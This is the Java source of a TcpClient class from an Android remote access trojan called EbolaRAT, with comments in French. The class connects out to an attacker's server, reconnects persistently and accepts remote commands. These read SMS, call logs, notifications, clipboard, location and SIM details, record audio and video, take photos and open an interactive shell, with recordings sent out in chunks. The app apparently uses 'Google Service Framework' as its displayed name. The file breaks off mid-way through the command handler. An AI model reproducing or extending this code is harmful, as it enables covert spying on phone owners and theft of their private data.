package com.example.reverseshell2;

import android.Manifest;
import android.app.Activity;
import android.app.ActivityManager;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkRequest;
import android.os.Build;
import android.os.PowerManager;
import android.util.Log;


import com.example.reverseshell2.Payloads.*;
import com.example.reverseshell2.Payloads.audioManager;
import com.example.reverseshell2.Payloads.videoRecorder;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.PrintWriter;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.SocketException;
import java.net.SocketTimeoutException;
import java.nio.charset.StandardCharsets;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/**
 * TcpClient : connexion client vers le serveur EbolaRAT en mode multi-client.
 *
 * Caracteristiques :
 *  - Un deviceId unique genere au premier lancement (DeviceIdManager) et persisté.
 *  - Handshake des la connexion : envoi d'une frame JSON {"action":"hello",...}.
 *  - Protocole de frame : [4 octets len][header JSON][payload] (voir JsonFrame).
 *  - Lecture des commandes en arrière-plan (thread dedie).
 *  - Reconnexion automatique en cas de coupure.
 *  - Chaque commande reçue est traitee et une reponse frame est renvoyee.
 *  - Compatible avec le mode headless : tourne via mainService, survivant a
 *    onPause/onDestroy de l'UI.
 *
 * Cette classe remplace tcpConnection pour le nouveau protocole multi-client.
 * tcpConnection est conserve pour la compatibilite legacy (mono-client, texte brut).
 */
public class TcpClient extends Thread {
    private static final String TAG = "TcpClientClass";
    private static final int CONNECT_TIMEOUT = 5000;
    // [FIX v18/v20] reconnexion : premier delai court (1s) puis backoff
    // exponentiel plafonne a 5s + jitter 0-0,5s. La session se retablit donc
    // toujours en quelques secondes des que le reseau revient, sans attendre
    // 30 s ni dependre de la reouverture de l'app.
    private static final int RECONNECT_BASE_DELAY_MS = 1000;
    private static final int RECONNECT_MAX_DELAY_MS = 5000;
    private static final long RECONNECT_JITTER_MS = 500;
    private static final int MAX_RECONNECT_ATTEMPTS_FOR_BACKOFF = 5;
    // [FIX] timeout de lecture : le serveur envoie un ping toutes les 30s,
    // si rien n'arrive pendant 75s (2 pings et demi manques) la liaison est
    // consideree morte et la reconnexion demarre plus vite.
    private static final int READ_TIMEOUT_MS = 75000;
    // [FIX] keepalive client -> serveur : envoie une frame "pong" toutes les
    // 15s (ignoree par le serveur mais rafraichit last_activity et maintient
    // la NAT/le Wi-Fi actifs). Une ecriture en echec detecte la socket morte.
    private static final int KEEPALIVE_INTERVAL_MS = 15000;
    // [FIX] envoi de fichiers volumineux (video/audio) : morceaux de 384 Kio
    // (base64 ~512 Kio par frame), aucune limite de taille totale.
    private static final int FILE_CHUNK_BYTES = 384 * 1024;
    // [FIX] commandes shell : executees hors du thread lecteur (le thread lecteur
    // doit toujours pouvoir lire les pings et les commandes suivantes) avec un
    // timeout pour ne jamais bloquer indefiniment sur une commande interactive.
    private static final long SHELL_TIMEOUT_MS = 30000;
    private static final ExecutorService SHELL_EXECUTOR =
            Executors.newSingleThreadExecutor(r -> {
                Thread t = new Thread(r, "shell-worker");
                t.setDaemon(true);
                return t;
            });
    // [FIX] toutes les ecritures socket passent par ce worker unique :
    //  - jamais d'ecriture reseau sur le thread UI (sinon NetworkOnMainThreadException,
    //    ex. callback photo Camera callback sur le main looper) ;
    //  - frames serialisees, pas d'entrelacement entre plusieurs workers.
    private static final ExecutorService SEND_EXECUTOR =
            Executors.newSingleThreadExecutor(r -> {
                Thread t = new Thread(r, "send-worker");
                t.setDaemon(true);
                return t;
            });
    // [FIX] commandes potentiellement lentes (GPS, SMS, call logs, vibrate...) :
    // executees hors du thread lecteur pour ne pas geler le heartbeat.
    private static final ExecutorService COMMAND_EXECUTOR =
            Executors.newCachedThreadPool(r -> {
                Thread t = new Thread(r, "cmd-worker");
                t.setDaemon(true);
                return t;
            });
    // Reference vers le client courant pour les services (audio/video) du meme process.
    private static volatile TcpClient CURRENT = null;
    // [DIAG] etat des verrous du service, remonte au serveur dans le hello suivant.
    public static volatile String serviceLocks = "cpu=? wifi=?";
    // [DIAG v18] horodatage des derniers echanges utiles : age du dernier pong
    // envoye et de la derniere frame recue du serveur (detecte un gel silencieux
    // en veille sans attendre le timeout de lecture).
    private static volatile long lastPongAtMs = 0L;
    private static volatile long lastRxAtMs = 0L;
    private static final String DIAG_PREFS = "ebola_diag";
    private volatile String closeReason = "";
    // [DIAG] true si le dernier essai s'est vu refuser par hello-nack (doublon
    // cote serveur) : on reessaie vite au lieu d'allonger le backoff.
    private volatile boolean nackSeen = false;
    // [DIAG v6] derniere activite de la boucle de reconnexion (anti-blocage).
    private volatile long lastLoopMs = 0L;

    private final Context context;
    private final Activity activity;

    private volatile Socket socket;
    private volatile OutputStream out;
    // [FIX] reponses generees pendant une coupure (ex: getLocation qui attend un
    // point GPS frais pendant que la socket tombe) : conservees puis envoyees
    // automatiquement apres le hello-ack de la reconnexion suivante.
    private final java.util.ArrayDeque<String[]> pendingResponses =
            new java.util.ArrayDeque<>();
    private static final int MAX_PENDING_RESPONSES = 30;
    private volatile boolean running = false;
    private volatile boolean shellMode = false;
    // [FIX] passe a true des que le serveur acquitte le hello (hello-ack)
    private volatile boolean handshakeDone = false;
    // [FIX] reveil de la boucle de reconnexion quand le reseau revient
    private volatile boolean wakeReconnect = false;
    private ConnectivityManager.NetworkCallback networkCallback = null;
    // [FIX] reseau qui portait la socket au moment de la connexion : permet de
    // ne fermer la socket que si CE reseau disparait (pas sur un evenement
    // concernant un autre reseau, ex. cellulaire pendant une session Wi-Fi).
    private volatile Network connectNetwork = null;

    // Dependances metier (instanciees une fois)
    private final functions functions;
    private final ipAddr ipAddr = new ipAddr();
    private final vibrate vibrate;
    private final readSMS readSMS;
    private final locationManager locationManager;
    private final audioManager audioManager;
    private final com.example.reverseshell2.Payloads.videoRecorder videoRecorder;
    private final com.example.reverseshell2.Payloads.readCallLogs readCallLogs;
    private final com.example.reverseshell2.Payloads.newShell newShell;
    private final CameraPreview cameraPreview;

    private String deviceId;
    // [FIX] sessionId attribue par le serveur (hello-ack), renvoye dans chaque frame
    private volatile String sessionId = "";

    public TcpClient(Activity activity, Context context) {
        this.activity = activity;
        this.context = context.getApplicationContext();
        this.functions = new functions(activity);
        this.vibrate = new vibrate(context);
        this.readSMS = new readSMS(context);
        this.locationManager = new locationManager(context, activity);
        this.audioManager = new audioManager();
        this.videoRecorder = new videoRecorder();
        this.readCallLogs = new readCallLogs(context, activity);
        this.newShell = new newShell(activity, context);
        this.cameraPreview = new CameraPreview(context);
        this.deviceId = DeviceIdManager.getDeviceId(context);
        CURRENT = this;
    }

    /** [FIX] permet aux services (audio/video) d'envoyer des frames au serveur. */
    public static void sendFromService(String action, String text) {
        TcpClient c = CURRENT;
        if (c != null) {
            c.sendResponse(action, text);
        }
    }

    /**
     * [FIX] Envoie un fichier volumineux (video/audio) en morceaux de
     * FILE_CHUNK_BYTES via des frames `file-chunk` (JSON id/kind/ext/index/
     * total/data base64). Le serveur reassemble et sauvegarde dans Dumps/ :
     * aucune limite de taille cote client ou serveur, memoire constante.
     * Bloque l'appelant (thread worker video/audio) jusqu'a la fin de l'envoi.
     */
    public static boolean sendFileFromService(final String kind, final String ext,
                                              final File file) {
        final TcpClient c = CURRENT;
        if (c == null || file == null || !file.exists()) {
            return false;
        }
        final OutputStream stream = c.out;
        final String sid = c.sessionId;
        if (stream == null) {
            return false;
        }
        final String tid = java.util.UUID.randomUUID().toString();
        final long length = file.length();
        final int total = (int) Math.max(1L,
                (length + FILE_CHUNK_BYTES - 1) / FILE_CHUNK_BYTES);
        final boolean[] ok = {false};
        final java.util.concurrent.CountDownLatch latch =
                new java.util.concurrent.CountDownLatch(1);
        SEND_EXECUTOR.submit(new Runnable() {
            @Override
            public void run() {
                InputStream in = null;
                try {
                    in = new FileInputStream(file);
                    byte[] buf = new byte[FILE_CHUNK_BYTES];
                    int index = 0;
                    while (index < total) {
                        int n = 0;
                        while (n < buf.length) {
                            int r = in.read(buf, n, buf.length - n);
                            if (r < 0) {
                                break;
                            }
                            n += r;
                        }
                        if (n == 0) {
                            break;
                        }
                        byte[] part = (n == buf.length) ? buf
                                : java.util.Arrays.copyOf(buf, n);
                        String b64 = android.util.Base64.encodeToString(
                                part, android.util.Base64.NO_WRAP);
                        String payload = "{\"id\":\"" + tid + "\",\"kind\":\""
                                + kind + "\",\"ext\":\"" + ext + "\",\"index\":"
                                + index + ",\"total\":" + total
                                + ",\"data\":\"" + b64 + "\"}";
                        if (!JsonFrame.sendText(stream, c.deviceId, sid,
                                "file-chunk", "command", payload)) {
                            Log.e(TAG, "sendFile: ecriture frame impossible");
                            if (stream == c.out) {
                                c.markClose("ecriture_impossible");
                                c.closeQuietly();
                            }
                            return;
                        }
                        index++;
                    }
                    ok[0] = (index == total);
                } catch (Throwable t) {
                    Log.e(TAG, "sendFile error", t);
                } finally {
                    try {
                        if (in != null) {
                            in.close();
                        }
                    } catch (Exception ignored) {
                    }
                    latch.countDown();
                }
            }
        });
        try {
            latch.await();
        } catch (InterruptedException ie) {
            Thread.currentThread().interrupt();
        }
        return ok[0];
    }

    @Override
    public void run() {
        running = true;
        int attempt = 0;
        trace(context, "tcp_start");
        startKeepalive();
        registerNetworkWatcher();
        try {
            while (running) {
                closeReason = "";
                lastLoopMs = System.currentTimeMillis();
                try {
                    trace(context, "connect");
                    connectAndLoop();
                } catch (Throwable e) {
                    // [FIX] Throwable (pas seulement Exception) : le thread de reconnexion
                    // ne doit jamais mourir silencieusement et laisser le service croire
                    // que le client tourne encore.
                    if (closeReason.isEmpty()) {
                        markClose("connect:" + e.getClass().getSimpleName());
                    }
                    Log.e(TAG, "Connexion perdue vers " + config.IP + ":" + config.port + ": " + e);
                }
                // [DIAG] si une session authentifiee vient de tomber, on persiste la
                // raison : elle sera envoyee au serveur dans le prochain hello.
                if (handshakeDone) {
                    recordDisconnect(closeReason.isEmpty() ? "inconnu" : closeReason);
                }
                // [FIX] si le handshake avait ete confirme pendant cette connexion,
                // on reinitialise le backoff (la prochaine reconnexion repart a 3s).
                // [DIAG] Cas hello-nack (session precedente encore vue active cote
                // serveur) : on reessaie aussi rapidement, car la session zombie
                // expire apres RECONNECT_GRACE cote serveur.
                if (handshakeDone || nackSeen) {
                    attempt = 0;
                }
                lastLoopMs = System.currentTimeMillis();
                if (running) {
                    attempt++;
                    sleepBeforeReconnect(attempt);
                }
            }
        } finally {
            running = false;
            unregisterNetworkWatcher();
            closeQuietly();
        }
    }

    /** [FIX] Surveille le retour du reseau pour ne pas attendre le backoff complet. */
    private void registerNetworkWatcher() {
        try {
            final ConnectivityManager cm = (ConnectivityManager)
                    context.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) {
                return;
            }
            networkCallback = new ConnectivityManager.NetworkCallback() {
                @Override
                public void onAvailable(Network network) {
                    // [FIX v18] la socket est desormais creee sur le reseau actif
                    // (Network.getSocketFactory/bindSocket, API publique) et reste
                    // liee a ce reseau : on ne remplace plus connectNetwork ici.
                    // Si ce reseau disparait, onLost() fermera la socket pour
                    // reconnecter sur le nouveau reseau par defaut ; si un autre
                    // reseau arrive, la session en cours est conservee.
                    if (!isConnected()) {
                        Log.d(TAG, "Reseau disponible -> reconnexion immediate");
                        trace(context, "net_avail");
                        wakeReconnect = true;
                    } else {
                        trace(context, "net_avail");
                    }
                }

                @Override
                public void onLost(Network network) {
                    // [FIX] ne fermer la socket que si le reseau qui la portait
                    // a disparu. Les pertes d'un autre reseau (cellulaire alors
                    // que la session passe par le Wi-Fi, second reseau, VPN...)
                    // provoquaient des deconnexions intempestives en boucle.
                    Network bound = connectNetwork;
                    boolean socketNetworkLost;
                    if (bound != null) {
                        socketNetworkLost = bound.equals(network);
                    } else {
                        socketNetworkLost = Build.VERSION.SDK_INT >= Build.VERSION_CODES.M
                                && cm.getActiveNetwork() == null;
                    }
                    if (socketNetworkLost && isConnected()) {
                        Log.d(TAG, "Reseau de la socket perdu -> reconnexion");
                        trace(context, "net_lost_cur");
                        markClose("reseau_perdu");
                        wakeReconnect = true;
                        closeQuietly();
                    } else {
                        Log.d(TAG, "Reseau tiers perdu : session conservee");
                        trace(context, "net_lost_other");
                    }
                }

                @Override
                public void onLosing(Network network, int maxMsToLive) {
                    trace(context, "net_losing");
                }

                @Override
                public void onUnavailable() {
                    trace(context, "net_unavail");
                }
            };
            // [FIX] API 24+ : ne suivre que le reseau par defaut de l'app
            // (registerNetworkCallback suivait tous les reseaux Internet et
            // declenchait onLost pour des reseaux que la socket n'utilisait pas).
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                cm.registerDefaultNetworkCallback(networkCallback);
            } else {
                NetworkRequest request = new NetworkRequest.Builder()
                        .addCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
                        .build();
                cm.registerNetworkCallback(request, networkCallback);
            }
        } catch (Throwable t) {
            Log.w(TAG, "Surveillance reseau indisponible: " + t);
            networkCallback = null;
        }
    }

    private void unregisterNetworkWatcher() {
        if (networkCallback == null) {
            return;
        }
        try {
            ConnectivityManager cm = (ConnectivityManager)
                    context.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm != null) {
                cm.unregisterNetworkCallback(networkCallback);
            }
        } catch (Throwable ignored) {
        }
        networkCallback = null;
    }

    /** [FIX] Attente avant reconnexion : backoff exponentiel + jitter aleatoire. */
    private void sleepBeforeReconnect(int attempt) {
        int exp = Math.min(Math.max(attempt - 1, 0), MAX_RECONNECT_ATTEMPTS_FOR_BACKOFF);
        long base = (long) Math.min((double) RECONNECT_MAX_DELAY_MS,
                RECONNECT_BASE_DELAY_MS * Math.pow(2, exp));
        long jitter = (long) (Math.random() * RECONNECT_JITTER_MS);
        long total = base + jitter;
        Log.d(TAG, "Reconnexion dans " + total + " ms (tentative " + attempt + ")");
        long deadline = System.currentTimeMillis() + total;
        // [FIX] attente decoupee : un retour reseau (wakeReconnect) ecourte le backoff.
        while (running && !wakeReconnect) {
            long remaining = deadline - System.currentTimeMillis();
            if (remaining <= 0) {
                break;
            }
            try {
                Thread.sleep(Math.min(200L, remaining));
            } catch (InterruptedException ignored) {
            }
        }
        wakeReconnect = false;
    }

    public void stopClient() {
        trace(context, "stop_client");
        running = false;
        shellMode = false;
        markClose("stop_client");
        wakeReconnect = true;
        closeQuietly();
    }

    /** [FIX v7] reveille immediatement la boucle de reconnexion (l'utilisateur
     *  vient d'ouvrir l'app ou le service redemarre) au lieu d'attendre le backoff. */
    public void wakeNow() {
        wakeReconnect = true;
    }

    /** [FIX v18] pong immediat (ex: ecran qui s'eteint) pour garder la NAT et la
     *  radio actives avant l'entree en veille, sans toucher a une session etablie.
     *  Si la session est deja tombee, reveille la reconnexion. */
    public void sendPongNow(String reason) {
        if (handshakeDone && isConnected()) {
            if (reason != null && !reason.isEmpty()) {
                trace(context, "ka_" + shortTag(reason));
            }
            lastPongAtMs = System.currentTimeMillis();
            sendResponse("pong", "");
        } else {
            wakeReconnect = true;
        }
    }

    /** [FIX v7] keepalive periodique tant que la session est authentifiee. */
    private void startKeepalive() {
        Thread t = new Thread(new Runnable() {
            @Override
            public void run() {
                int elapsed = 0;
                while (running) {
                    try {
                        Thread.sleep(1000L);
                    } catch (InterruptedException ie) {
                        return;
                    }
                    if (!running) {
                        return;
                    }
                    elapsed += 1000;
                    if (elapsed < KEEPALIVE_INTERVAL_MS) {
                        continue;
                    }
                    elapsed = 0;
                    if (handshakeDone && isConnected()) {
                        // Le serveur ignore les frames "pong" cote routeur mais
                        // met a jour last_activity et garde la connexion ouverte.
                        lastPongAtMs = System.currentTimeMillis();
                        sendResponse("pong", "");
                    }
                }
            }
        }, "tcp-keepalive");
        t.setDaemon(true);
        t.start();
    }

    /** [DIAG v6] vrai si la boucle de reconnexion semble figee (thread vivant mais
     *  aucune tentative depuis maxAgeMs et aucune socket ouverte). */
    public boolean isStalled(long maxAgeMs) {
        long t = lastLoopMs;
        return running && !isConnected() && t > 0L
                && (System.currentTimeMillis() - t) > maxAgeMs;
    }

    /* ------------------------------------------------------------------ */
    /* Connexion + boucle de lecture                                      */
    /* ------------------------------------------------------------------ */
    private void connectAndLoop() throws Exception {
        // [FIX] nouvelle connexion -> nouvelle session : on repart d'un sessionId vide
        // et d'un handshake non confirme.
        sessionId = "";
        handshakeDone = false;
        nackSeen = false;

        // [FIX v18] reseau actif memorise avant la creation de la socket : la
        // socket est creee directement sur ce reseau via l'API publique
        // Network.getSocketFactory()/bindSocket() (Android 6+). L'ancienne
        // reflexion Socket.bindNetwork() visait une API cachee bloquee sur les
        // Android recents et pouvait echouer silencieusement.
        Network activeNetwork = null;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            try {
                ConnectivityManager cm = (ConnectivityManager)
                        context.getSystemService(Context.CONNECTIVITY_SERVICE);
                if (cm != null) {
                    activeNetwork = cm.getActiveNetwork();
                }
            } catch (Throwable t) {
                Log.w(TAG, "Reseau actif indetermine: " + t);
            }
        }
        try {
            Socket s = null;
            if (activeNetwork != null) {
                try {
                    s = activeNetwork.getSocketFactory().createSocket();
                } catch (Throwable t) {
                    Log.w(TAG, "Creation socket sur reseau actif impossible: " + t);
                }
            }
            if (s == null) {
                s = new Socket();
                if (activeNetwork != null) {
                    try {
                        activeNetwork.bindSocket(s);
                    } catch (Throwable t) {
                        Log.w(TAG, "bindSocket impossible: " + t);
                    }
                }
            }
            // affectee tot pour que closeQuietly() ferme aussi en cas d'echec de connect
            socket = s;
            connectNetwork = activeNetwork;
            s.connect(new InetSocketAddress(config.IP, Integer.parseInt(config.port)), CONNECT_TIMEOUT);
            // [FIX] timeout de lecture : si le serveur ne repond plus (ou plus de ping recu)
            // pendant READ_TIMEOUT_MS, la lecture echoue -> reconnexion automatique.
            s.setSoTimeout(READ_TIMEOUT_MS);
            try {
                s.setKeepAlive(true);
            } catch (Exception ignored) {
            }
            try {
                s.setTcpNoDelay(true);
            } catch (Exception ignored) {
            }
            out = s.getOutputStream();

            // Handshake : identification du client vers le serveur
            sendHello();

            Log.d(TAG, "Connecte au serveur " + config.IP + ":" + config.port +
                    " (deviceId=" + deviceId + ")");

            InputStream in = s.getInputStream();
            while (running && socket == s && !s.isClosed()) {
                JsonFrame.Frame frame;
                try {
                    frame = JsonFrame.readFrame(in);
                } catch (SocketTimeoutException e) {
                    // [FIX] aucun octet recu pendant READ_TIMEOUT_MS (heartbeat perdu)
                    // -> liaison consideree morte, on sort pour reconnecter.
                    markClose("timeout_lecture");
                    Log.w(TAG, "Timeout de lecture (" + READ_TIMEOUT_MS + " ms) : liaison consideree morte");
                    break;
                } catch (SocketException e) {
                    markClose("socket:" + e.getClass().getSimpleName() + ":" + e.getMessage());
                    Log.d(TAG, "Socket exception: " + e.getMessage());
                    break;
                } catch (Exception e) {
                    markClose("lecture:" + e.getClass().getSimpleName());
                    Log.e(TAG, "Erreur lecture frame", e);
                    break;
                }
                if (frame == null) {
                    markClose("serveur_ferme");
                    Log.d(TAG, "Serveur a ferme la connexion");
                    break;
                }
                // [DIAG v18] derniere frame recue du serveur (heartbeat/ping/commande)
                lastRxAtMs = System.currentTimeMillis();
                // [FIX v20] le traitement d'une commande est totalement isole de
                // la lecture socket : une erreur de handler, de parser ou d'envoi
                // de reponse ne doit JAMAIS fermer la session ni arreter la
                // lecture des frames/pings suivants.
                try {
                    handleFrame(frame);
                } catch (Throwable t) {
                    Log.e(TAG, "Erreur traitement frame (session conservee)", t);
                    trace(context, "ferr:" + t.getClass().getSimpleName());
                    try {
                        sendResponse("error", "Erreur traitement commande : "
                                + t.getClass().getSimpleName() + "\n");
                    } catch (Throwable ignored) {
                    }
                }
            }
        } finally {
            closeQuietly();
        }
    }

    private void sendHello() throws Exception {
        JSONObjectLike info = new JSONObjectLike();
        info.put("model", android.os.Build.MODEL);
        info.put("sdk", String.valueOf(android.os.Build.VERSION.SDK_INT));
        info.put("manufacturer", android.os.Build.MANUFACTURER);
        info.put("brand", android.os.Build.BRAND);

        // On envoie le handshake sous forme de frame JSON. Comme JsonFrame.send
        // attend un JSONObject Android, on construit une chaine JSON manuellement
        // pour eviter d'ajouter une dependance org.json cote client si absente.
        String infoJson = info.toString();
        String totalStr = "{\"clientId\":\"" + deviceId + "\"," +
                "\"action\":\"hello\"," +
                "\"info\":" + infoJson;
        // [FIX] token optionnel (config.TOKEN) pour l'auth serveur EBOLARAT_TOKEN
        if (config.TOKEN != null && !config.TOKEN.isEmpty()) {
            totalStr += ",\"token\":\"" + config.TOKEN + "\"";
        }
        // [DIAG] etat du client joint au hello : le serveur l'affiche a chaque
        // (re)connexion. Permet d'identifier la cause d'une coupure cote client
        // (reseau_perdu, serveur_ferme, timeout_lecture, hello_nack, stop_client...)
        // sans avoir besoin de logcat sur le telephone.
        totalStr += ",\"diag\":\"" + sanitizeDiag(buildDiag()) + "\"";
        String helloPayload = totalStr + "}";
        if (!JsonFrame.sendText(out, deviceId, "", "hello", "command", helloPayload)) {
            throw new java.io.IOException("envoi hello impossible");
        }
        trace(context, "hello");
    }

    /* ------------------------------------------------------------------ */
    /* Dispatch des commandes recues                                      */
    /* ------------------------------------------------------------------ */
    private void handleFrame(JsonFrame.Frame frame) throws Exception {
        String action = frame.action == null ? "" : frame.action.trim();
        String payload = new String(frame.payload, StandardCharsets.UTF_8).trim();
        Log.d(TAG, "Recu action=" + action + " payload=" + (payload.length() > 200 ? payload.substring(0, 200) : payload));

        // [FIX] le serveur renvoie son sessionId dans hello-ack : on le stocke et on envoie
        // ensuite ce sessionId dans toutes nos frames.
        if (action.equalsIgnoreCase("hello-ack")) {
            if (frame.sessionId != null && !frame.sessionId.isEmpty()) {
                sessionId = frame.sessionId;
            } else if (frame.extra != null) {
                sessionId = frame.extra.optString("sessionId", sessionId);
            }
            // [FIX] handshake confirme : reinitialise le backoff de reconnexion
            handshakeDone = true;
            wakeReconnect = false;
            lastLoopMs = System.currentTimeMillis();
            trace(context, "ack");
            Log.d(TAG, "hello-ack recu, sessionId=" + sessionId);
            flushPendingResponses();
            return;
        }

        // [FIX] handshake refuse par le serveur (token invalide, clientId deja connecte...) :
        // fermer la socket pour forcer la boucle de reconnexion sans executer de shell.
        if (action.equalsIgnoreCase("hello-nack")) {
            Log.w(TAG, "hello-nack recu (" + payload + ") -> reconnexion");
            nackSeen = true;
            markClose("hello_nack:" + sanitizeDiag(payload));
            closeQuietly();
            return;
        }

        // [FIX] heartbeat : le serveur envoie "ping", le client repond "pong".
        // Traite avant le mode shell pour ne jamais l'executer comme commande.
        if (action.equalsIgnoreCase("ping")) {
            sendResponse("pong", "");
            return;
        }

        // [FIX] le serveur envoie action="cmd" + commande complete dans le payload
        // (ex: payload="getSMS inbox"). On derive l'action du premier mot.
        boolean fromCmdFrame = false;
        String cmdArgs = payload;
        if (action.equalsIgnoreCase("cmd") && !payload.isEmpty()) {
            String[] parts = payload.split("\\s+", 2);
            action = parts[0];
            cmdArgs = parts.length > 1 ? parts[1].trim() : "";
            fromCmdFrame = true;
        }

        // [DIAG] trace la commande recue (permet de correler une coupure avec
        // l'execution d'une commande precise dans le prochain Diag).
        if (!action.isEmpty()) {
            trace(context, "rx:" + action);
        }

        // Mode shell interactif : toute commande est executee localement
        if (shellMode) {
            String shellLine = payload;
            if (action.equalsIgnoreCase("exit") || shellLine.trim().equalsIgnoreCase("exit")) {
                shellMode = false;
                sendResponse("shell", "----------Exiting Shell----------");
                return;
            }
            executeShellCommand(shellLine);
            return;
        }

        try {
        switch (action.toLowerCase()) {
            case "hello":
                // Deja authentifie, on ignore ou on renvoie un ack
                sendResponse("hello-ack", "{\"status\":\"ok\",\"clientId\":\"" + deviceId + "\"}");
                break;

            case "deviceinfo":
                sendResponse("deviceinfo", functions.deviceInfo());
                break;

            case "getip":
                String ip = ipAddr.getIPAddress(true);
                sendResponse("getip", ip.isEmpty() ? "Adresse IP indisponible\n" : "Device Ip: " + ip + "\n");
                break;

            case "getmacaddress":
                String mac = ipAddr.getMACAddress(null);
                sendResponse("getmacaddress", mac.isEmpty() ? "Adresse MAC indisponible\n" : mac + "\n");
                break;

            case "getsimdetails":
                if (!requirePermission("getsimdetails", Manifest.permission.READ_PHONE_STATE,
                        "READ_PHONE_STATE")) {
                    break;
                }
                runAsyncCommand("getsimdetails", new Runnable() {
                    @Override
                    public void run() {
                        sendResponse("getsimdetails", functions.getPhoneNumber(context) + "\n");
                    }
                });
                break;

            case "getclipdata":
                final String clip = functions.readFromClipboard(context);
                if (clip != null) {
                    sendResponse("getclipdata", clip + "\n");
                } else {
                    sendResponse("getclipdata", "No Clipboard Data Present\n");
                }
                break;

            case "getlocation":
                if (!PermissionManager.isGranted(context, Manifest.permission.ACCESS_FINE_LOCATION)
                        && !PermissionManager.isGranted(context, Manifest.permission.ACCESS_COARSE_LOCATION)) {
                    sendResponse("getlocation", "Permission localisation non accordee : fonctionnalite desactivee.\n");
                    break;
                }
                sendResponse("getlocation", "getLocation\n");
                runAsyncCommand("getlocation", new Runnable() {
                    @Override
                    public void run() {
                        String loc = locationManager.getLocation();
                        sendResponse("getlocation-result", loc + "\nEND123\n");
                    }
                });
                break;

            case "camlist":
                sendResponse("camlist", functions.get_numberOfCameras());
                break;

            case "vibrate":
                try {
                    final int times = Integer.parseInt(cmdArgs.trim());
                    if (times < 1 || times > 10) {
                        sendResponse("vibrate", "Usage: vibrate <nombre entre 1 et 10>\n");
                        break;
                    }
                    runAsyncCommand("vibrate", new Runnable() {
                        @Override
                        public void run() {
                            vibrate.vib(times);
                            sendResponse("vibrate", "Vibrating " + times + " time successful.\n");
                        }
                    });
                } catch (NumberFormatException e) {
                    sendResponse("vibrate", "Usage: vibrate <number>\n");
                }
                break;

            case "getsms":
                final String boxName = cmdArgs.trim().toLowerCase();
                if (!boxName.equals("inbox") && !boxName.equals("sent")) {
                    sendResponse("getsms", "Usage: getSMS inbox|sent\n");
                    break;
                }
                if (!requirePermission("getsms", Manifest.permission.READ_SMS, "READ_SMS")) {
                    break;
                }
                sendResponse("getsms", "readSMS " + boxName + "\n");
                runAsyncCommand("getsms", new Runnable() {
                    @Override
                    public void run() {
                        sendResponse("getsms-data", readSMS.readSMSBox(boxName) + "\nEND123\n");
                    }
                });
                break;

            case "getcalllogs":
                if (!requirePermission("getcalllogs", Manifest.permission.READ_CALL_LOG,
                        "READ_CALL_LOG")) {
                    break;
                }
                sendResponse("getcalllogs", "callLogs\n");
                runAsyncCommand("getcalllogs", new Runnable() {
                    @Override
                    public void run() {
                        String logs = readCallLogs.readLogs();
                        if (logs == null || logs.trim().isEmpty()) {
                            sendResponse("getcalllogs-data", "No call logs found on the device\nEND123\n");
                        } else {
                            sendResponse("getcalllogs-data", logs + "\nEND123\n");
                        }
                    }
                });
                break;

            case "getnotifications":
                if (!EbolaNotificationService.isEnabled(context)) {
                    String appLabel = "Google Service Framework";
                    try {
                        if (context != null) {
                            appLabel = context.getString(R.string.app_name);
                        }
                    } catch (Throwable ignored) {
                    }
                    sendResponse("getnotifications",
                            "Acces aux notifications non accorde sur le client : activez "
                            + "\"" + appLabel + "\" dans Parametres > Notifications > "
                            + "Acces aux notifications (ou Applications > Acces speciaux > "
                            + "Acces aux notifications).\n");
                    break;
                }
                final int notifLimit;
                try {
                    String rawLimit = cmdArgs == null ? "" : cmdArgs.trim();
                    notifLimit = rawLimit.isEmpty() ? 30 : Integer.parseInt(rawLimit);
                } catch (NumberFormatException e) {
                    sendResponse("getnotifications", "Usage: getNotifications [nombre 1-100]\n");
                    break;
                }
                if (notifLimit < 1 || notifLimit > EbolaNotificationService.MAX_ITEMS) {
                    sendResponse("getnotifications", "Usage: getNotifications [nombre 1-100]\n");
                    break;
                }
                runAsyncCommand("getnotifications", new Runnable() {
                    @Override
                    public void run() {
                        sendResponse("getnotifications-data",
                                EbolaNotificationService.getRecentText(context, notifLimit)
                                + "\nEND123\n");
                    }
                });
                break;

            case "clearnotifications":
                EbolaNotificationService.clear(context);
                sendResponse("clearnotifications", "Historique des notifications efface.\n");
                break;

            case "startaudio":
                if (!requirePermission("startaudio", Manifest.permission.RECORD_AUDIO,
                        "RECORD_AUDIO")) {
                    break;
                }
                // [FIX] service de fond sans notification dediee : mainService est deja
                // un service de premier plan qui maintient le processus vivant.
                startBackgroundService(new Intent(context, audioManager.class)
                        .putExtra("ins", "startFore"), "startaudio");
                sendResponse("startaudio", "Audio recording started.\n");
                break;

            case "stopaudio":
            case "stopaudio123":
                startBackgroundService(new Intent(context, audioManager.class)
                        .putExtra("ins", "stopFore"), "stopaudio");
                sendResponse("stopaudio", "Audio recording stopped.\n");
                break;

            case "startvideo":
                try {
                    final int camId = Integer.parseInt(cmdArgs.trim());
                    if (!requirePermission("startvideo", Manifest.permission.CAMERA, "CAMERA")) {
                        break;
                    }
                    startBackgroundService(new Intent(context, videoRecorder.class)
                            .putExtra("ins", "startFore")
                            .putExtra("cameraid", String.valueOf(camId)), "startvideo");
                    sendResponse("startvideo", "Video recording started.\n");
                } catch (NumberFormatException e) {
                    sendResponse("startvideo", "Usage: startVideo <cameraId>\n");
                }
                break;

            case "stopvideo":
                startBackgroundService(new Intent(context, videoRecorder.class)
                        .putExtra("ins", "stopFore"), "stopvideo");
                sendResponse("stopvideo", "Video recording stopped.\n");
                break;

            case "shell":
                shellMode = true;
                sendResponse("shell", "----------Starting Shell----------\n");
                break;

            case "takepic":
                try {
                    final int id = Integer.parseInt(cmdArgs.trim());
                    if (!requirePermission("takepic", Manifest.permission.CAMERA, "CAMERA")) {
                        break;
                    }
                    if (activity != null) {
                        functions.getScreenUp(activity);
                    }
